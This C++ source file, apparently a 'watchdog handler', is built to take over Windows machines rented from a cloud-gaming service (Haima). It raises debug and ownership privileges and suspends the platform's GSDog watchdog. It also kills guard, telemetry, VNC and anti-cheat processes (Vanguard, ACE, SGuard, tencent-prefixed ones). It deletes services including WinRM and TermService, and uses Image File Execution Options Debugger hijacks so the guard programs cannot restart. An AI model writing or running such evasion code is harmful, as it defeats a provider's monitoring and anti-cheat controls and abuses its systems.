// nexora_watchdog.cpp - Cloud-desk / Haima watchdog handler
// Target: Windows 10/11 x64, MSVC C++20
// Build: cl /nologo /std:c++20 /EHsc /O2 /MT nexora_watchdog.cpp /link advapi32.lib ntdll.lib

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <winternl.h>
#include <iostream>
#include <string>
#include <vector>
#include <unordered_set>
#include <thread>
#include <chrono>
#include <algorithm>
#include <cstdio>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ntdll.lib")

typedef LONG(NTAPI* NtSuspendProcessFn)(HANDLE);

static bool enable_priv(const wchar_t* name) {
    HANDLE tok = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return false;
    LUID luid{};
    bool ok = LookupPrivilegeValueW(nullptr, name, &luid) != 0;
    if (ok) {
        TOKEN_PRIVILEGES tp{};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), nullptr, nullptr) &&
             GetLastError() == ERROR_SUCCESS;
    }
    CloseHandle(tok);
    return ok;
}

static std::vector<DWORD> find_pids(const std::wstring& name) {
    std::vector<DWORD> pids;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return pids;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, name.c_str()) == 0)
                pids.push_back(pe.th32ProcessID);
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pids;
}

static bool suspend_pid(DWORD pid) {
    HANDLE h = OpenProcess(PROCESS_SUSPEND_RESUME | PROCESS_SET_INFORMATION | PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!h) return false;
    auto fn = (NtSuspendProcessFn)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtSuspendProcess");
    bool ok = fn && fn(h) >= 0;
    CloseHandle(h);
    return ok;
}

static bool kill_pid(DWORD pid) {
    HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (!h) return false;
    BOOL ok = TerminateProcess(h, 1);
    CloseHandle(h);
    return ok != 0;
}

static bool stop_and_delete_service(const std::wstring& name) {
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return false;
    bool ok = false;
    SC_HANDLE svc = OpenServiceW(scm, name.c_str(), DELETE | SERVICE_STOP | SERVICE_QUERY_STATUS);
    if (svc) {
        SERVICE_STATUS st{};
        ControlService(svc, SERVICE_CONTROL_STOP, &st);
        ok = DeleteService(svc) != 0;
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
    return ok;
}

static bool block_ifeo(const std::wstring& exe, HKEY root) {
    const std::wstring path =
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\" + exe;
    HKEY hk = nullptr;
    if (RegCreateKeyExW(root, path.c_str(), 0, nullptr, 0, KEY_SET_VALUE, nullptr, &hk, nullptr) == ERROR_SUCCESS) {
        const wchar_t* dbg = L"RtlQueryPerformanceCounter";
        RegSetValueExW(hk, L"Debugger", 0, REG_SZ,
                       (const BYTE*)dbg, (DWORD)((wcslen(dbg) + 1) * sizeof(wchar_t)));
        RegCloseKey(hk);
        return true;
    }
    return false;
}

static bool clear_ifeo(const std::wstring& exe, HKEY root) {
    const std::wstring path =
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\" + exe;
    LONG r = RegDeleteKeyExW(root, path.c_str(), KEY_WOW64_64KEY, 0);
    if (r != ERROR_SUCCESS)
        r = RegDeleteKeyExW(root, path.c_str(), KEY_WOW64_32KEY, 0);
    return r == ERROR_SUCCESS;
}

// ===== Target sets =====

// Suspended, hindi pinapatay (GSDog pattern)
static const std::vector<std::wstring> kSuspendOnly = {
    L"GSDog.exe", L"gsdog.exe"
};

// Pinapatay (lahat ng iba maliban sa GameViewer stream host)
static const std::vector<std::wstring> kKillTargets = {
    // Haima / Desk-Game core
    L"hm-gs-proxy.exe", L"GameServer.exe",
    L"DeviceDispatchMonitor.exe", L"DispatchMonitor.exe",
    L"QMProxy.exe", L"GameGuard.exe",
    L"nxprun.exe", L"nxpauxsvc.exe", L"categraf.exe",
    // Launcher / streaming (hindi GameViewer)
    L"LinkeLauncher.exe", L"CloudGamingDesktop.exe",
    L"GameViewerService.exe", L"GameViewerHealth.exe",
    // Remote / VNC
    L"tvnserver.exe", L"winvnc.exe", L"vncserver.exe",
    L"uvnc_service.exe", L"STVncService.exe", L"vncagent.exe",
    // Process / telemetry
    L"supervisord.exe", L"supervisord_alert_listener.exe",
    L"filebeat.exe", L"aria2c.exe", L"websocket.exe",
    L"AtSocket.exe", L"AtUpDownProNode.exe", L"AtDeksTop.exe",
    L"AtGameLauncherNode.exe", L"secure.exe", L"testDanger.exe", L"A3.exe",
    // Anti-cheat (game-side)
    L"ACE-Tray.exe", L"Vanguard.exe", L"SGuard.exe",
    // Anti-shutdown
    L"shutdown.exe", L"logoff.exe"
};

// Prefix kill targets (wildcards)
static const std::vector<std::wstring> kKillPrefixes = {
    L"tencent", L"tencent"
};

// Services to stop/delete
static const std::vector<std::wstring> kServices = {
    L"HaimaService", L"HaimaAgent", L"HaimaGuard", L"hmcpfcd",
    L"ServiceGuard", L"ProcessGuard",
    L"LinkeLauncher", L"CloudGamingDesktop",
    L"RemoteShutdown", L"TermService", L"RemoteRegistry", L"WinRM"
};

// IFEO block targets (gaya ng sa Haima unlock)
static const std::vector<std::wstring> kIfeoTargets = {
    L"GSDog.exe", L"gsdog.exe", L"hm-gs-proxy.exe",
    L"GameServer.exe", L"DeviceDispatchMonitor.exe", L"DispatchMonitor.exe",
    L"QMProxy.exe", L"GameGuard.exe", L"nxprun.exe", L"nxpauxsvc.exe",
    L"categraf.exe", L"LinkeLauncher.exe", L"CloudGamingDesktop.exe",
    L"GameViewerService.exe", L"GameViewerHealth.exe"
};

static std::vector<std::wstring> enumerate_names() {
    std::vector<std::wstring> out;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return out;
    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do { out.emplace_back(pe.szExeFile); } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return out;
}

int main() {
    SetConsoleOutputCP(CP_UTF8);
    SetConsoleTitleW(L"NEXORA WATCHDOG HANDLER");

    std::cout << "==== NEXORA WATCHDOG HANDLER ====\n";

    enable_priv(SE_DEBUG_NAME);
    enable_priv(SE_TAKE_OWNERSHIP_NAME);
    enable_priv(SE_RESTORE_NAME);
    enable_priv(SE_BACKUP_NAME);

    // 1. Suspend GSDog (keep alive)
    for (const auto& n : kSuspendOnly) {
        for (DWORD pid : find_pids(n)) {
            if (suspend_pid(pid)) {
                std::wcout << L"[SUSPEND] " << n << L" pid=" << pid << L"\n";
            } else {
                std::wcout << L"[FAIL suspend] " << n << L" pid=" << pid << L"\n";
            }
        }
    }

    // 2. Kill targets (exact name match, leave GameViewer alone)
    auto all_names = enumerate_names();
    std::unordered_set<std::wstring> all_set;
    for (const auto& n : all_names) {
        std::wstring lower = n;
        std::transform(lower.begin(), lower.end(), lower.begin(), ::towlower);
        all_set.insert(lower);
    }

    for (const auto& n : kKillTargets) {
        if (_wcsicmp(n.c_str(), L"GameViewer.exe") == 0) continue; // skip stream host
        for (DWORD pid : find_pids(n)) {
            if (kill_pid(pid)) {
                std::wcout << L"[KILL] " << n << L" pid=" << pid << L"\n";
            }
        }
    }

    // Prefix kills (tencent*)
    for (const auto& n : all_names) {
        for (const auto& pre : kKillPrefixes) {
            if (n.size() >= pre.size() && _wcsnicmp(n.c_str(), pre.c_str(), pre.size()) == 0) {
                if (n.size() >= 4 && n.substr(n.size()-4) == L".exe") {
                    for (DWORD pid : find_pids(n)) {
                        if (kill_pid(pid)) {
                            std::wcout << L"[KILL prefix] " << n << L" pid=" << pid << L"\n";
                        }
                    }
                }
            }
        }
    }

    // 3. Services stop/delete
    for (const auto& s : kServices) {
        bool ok = stop_and_delete_service(s);
        std::wcout << L"[SVC] " << s << L" -> " << (ok ? L"deleted" : L"miss") << L"\n";
    }

    // 4. IFEO block sa HKLM + HKCU
    for (const auto& e : kIfeoTargets) {
        block_ifeo(e, HKEY_LOCAL_MACHINE);
        block_ifeo(e, HKEY_CURRENT_USER);
        std::wcout << L"[IFEO] block " << e << L"\n";
    }

    // 5. Clear shutdown/logoff IFEO kung naka-block
    if (clear_ifeo(L"shutdown.exe", HKEY_LOCAL_MACHINE))
        std::cout << "[IFEO clear] shutdown.exe\n";
    if (clear_ifeo(L"logoff.exe", HKEY_LOCAL_MACHINE))
        std::cout << "[IFEO clear] logoff.exe\n";

    std::cout << "[*] Done. Holding 5s...\n";
    std::this_thread::sleep_for(std::chrono::seconds(5));
    return 0;
}